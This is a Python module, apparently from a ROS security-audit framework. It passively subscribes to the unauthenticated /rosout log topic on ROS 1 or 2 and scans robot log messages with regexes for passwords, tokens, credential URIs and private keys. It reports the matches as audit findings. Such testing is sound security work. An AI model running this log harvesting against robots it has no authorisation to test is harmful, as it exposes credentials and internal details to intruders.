"""ros_log_exfil: passively collect logs through /rosout.

All ROS nodes publish log messages to /rosout (ROS 1: rosgraph_msgs/Log; ROS 2: rcl_interfaces/msg/Log). Subscribing requires no authentication or prior system knowledge, providing low-effort intelligence. This module groups messages by source node and level, then applies secret-detection patterns to text (credentials, tokens, keys, and paths).

Shared module (`ROS_VERSION="any"`): registered in both workers; select ROS 1 (rospy) or ROS 2 (rclpy) through params.ros_version using lazy imports."""
from __future__ import annotations

import json
import os
import re
import time
from collections import Counter

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams, install_graceful_sigterm

# Reuse the secret-detection heuristic from param_dump / credential_sniff.
_SENSITIVE_PATTERNS = [
    (re.compile(r"password|passwd|secret|token|api_key|apikey|credential", re.I), Severity.CRITICAL, "Possible credential"),
    (re.compile(r"(?:ssh|ftp|amqp|mongodb|postgres|mysql)://[^\s\"']+", re.I), Severity.HIGH, "URI with possible credentials"),
    (re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"), Severity.CRITICAL, "Private key"),
    (re.compile(r"(?:/home/|/root/|/etc/|/var/)[^\s\"']+"), Severity.LOW, "System path"),
]

# Numeric level → label (consistent in ROS 1 and ROS 2: DEBUG=10/1 … FATAL=50/16,
# used only for best-effort readable reporting).
_CAP_MESSAGES = 5000


def _scan_secret(text: str):
    for pattern, severity, label in _SENSITIVE_PATTERNS:
        if pattern.search(text):
            return severity, label
    return None


class RosLogExfilModule(AttackModule):
    MODULE_NAME = "ros_log_exfil"
    ROS_VERSION = "any"
    PHASE = "post"
    DEFAULT_DURATION = 20
    DESCRIPTION = (
        "Passive subscription to /rosout without authentication. Structures logs by "
        "node and severity, and detects credentials/tokens/sensitive paths. ROS 1 and 2."
    )
    REQUIRED_PARAMS: list[str] = []
    OPTIONAL_PARAMS = ["duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if params.ros_version == "1" and not params.master_uri:
            raise ValueError("Required parameter 'master_uri' for ROS 1")

    def run(self, params: TargetParams) -> AuditReportSchema:
        duration = min(max(params.duration_seconds, 1), 120)
        self.log.info(f"Exfiltrating /rosout for {duration}s (ROS {params.ros_version})")

        by_node: dict[str, int] = Counter()
        secrets: list[dict] = []
        total = {"n": 0}

        def handle(node_name: str, msg_text: str):
            if total["n"] >= _CAP_MESSAGES:
                return
            total["n"] += 1
            by_node[node_name] += 1
            hit = _scan_secret(msg_text)
            if hit and len(secrets) < 200:
                sev, label = hit
                secrets.append({
                    "node": node_name, "label": label, "severity": sev.value,
                    "snippet": msg_text[:200],
                })
                self.log.warning(f"[SENSITIVE] {label} in log from {node_name}: {msg_text[:80]}")

        if params.ros_version == "1":
            self._run_ros1(params, duration, handle)
        else:
            self._run_ros2(params, duration, handle)

        findings: list[Finding] = []
        worst = Severity.INFO
        order = [Severity.INFO, Severity.LOW, Severity.MEDIUM, Severity.HIGH, Severity.CRITICAL]
        for s in secrets:
            sev = Severity(s["severity"])
            if order.index(sev) > order.index(worst):
                worst = sev
            findings.append(Finding(
                title=f"{s['label']} on /rosout (node {s['node']})",
                description=(
                    f"Node '{s['node']}' logged text on /rosout matching a pattern for "
                    f"sensitive data. /rosout is readable by any participant without authentication."
                ),
                evidence=f"snippet: {s['snippet']}",
                severity=sev,
                confidence="confirmed",
            ))

        if total["n"] > 0 and worst == Severity.INFO:
            worst = Severity.LOW
        # Informational exposure finding (when log traffic is present).
        if total["n"] > 0:
            findings.append(Finding(
                title=f"Logs from {len(by_node)} node(s) accessible via /rosout",
                description=(
                    "The /rosout logging channel exposes internal node activity without "
                    "authentication: error levels, file/function names, and messages that "
                    "may reveal the robot's internal logic."
                ),
                evidence=f"messages={total['n']} | by_node={dict(by_node)}",
                severity=Severity.LOW,
                confidence="confirmed",
            ))

        if total["n"] == 0:
            findings.append(Finding(
                title="No activity on /rosout during the window",
                description=(
                    "No log messages were captured. Possible causes: silent nodes, "
                    "incorrect domain/master, or DDS multicast is blocked."
                ),
                evidence=f"duration={duration}s",
                severity=Severity.INFO,
                confidence="likely",
            ))

        self.log.success(f"log_exfil complete: {total['n']} messages, {len(secrets)} sensitive.")
        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=worst,
            summary=f"{total['n']} logs from {len(by_node)} node(s) via /rosout; {len(secrets)} with sensitive data.",
            findings=findings,
            raw_output=json.dumps(
                {"total": total["n"], "by_node": dict(by_node), "secrets": secrets},
                indent=2, ensure_ascii=False,
            ),
            success=True,
        )

    # ── ROS 1 (rospy) ────────────────────────────────────────────────────────
    def _run_ros1(self, params: TargetParams, duration: int, handle):
        import rospy
        from rosgraph_msgs.msg import Log

        os.environ["ROS_MASTER_URI"] = params.master_uri
        if params.force_host_mapping:
            from modules.ros1_recon import _apply_host_mapping
            _apply_host_mapping(params.force_host_mapping)

        rospy.init_node("rosario_log_exfil", anonymous=True, disable_signals=True)
        install_graceful_sigterm("exfiltration cancelled")

        def cb(msg):
            handle(msg.name or "<unknown>", msg.msg or "")

        sub = rospy.Subscriber("/rosout", Log, cb)
        end = time.time() + duration
        while time.time() < end and not rospy.is_shutdown():
            time.sleep(0.2)
        sub.unregister()
        rospy.signal_shutdown("log exfil complete")

    # ── ROS 2 (rclpy) ────────────────────────────────────────────────────────
    def _run_ros2(self, params: TargetParams, duration: int, handle):
        os.environ["ROS_DOMAIN_ID"] = str(int(params.ros_domain_id))

        import rclpy
        from rcl_interfaces.msg import Log

        rclpy.init()
        node = rclpy.create_node("rosario_log_exfil")

        def cb(msg):
            handle(getattr(msg, "name", "") or "<unknown>", getattr(msg, "msg", "") or "")

        # /rosout in ROS 2 uses the default QoS (RELIABLE/VOLATILE); the default for
        # create_subscription is compatible for receiving live logs.
        sub = node.create_subscription(Log, "/rosout", cb, 10)
        end = time.time() + duration
        try:
            while time.time() < end:
                rclpy.spin_once(node, timeout_sec=0.2)
        finally:
            node.destroy_subscription(sub)
            node.destroy_node()
            rclpy.shutdown()
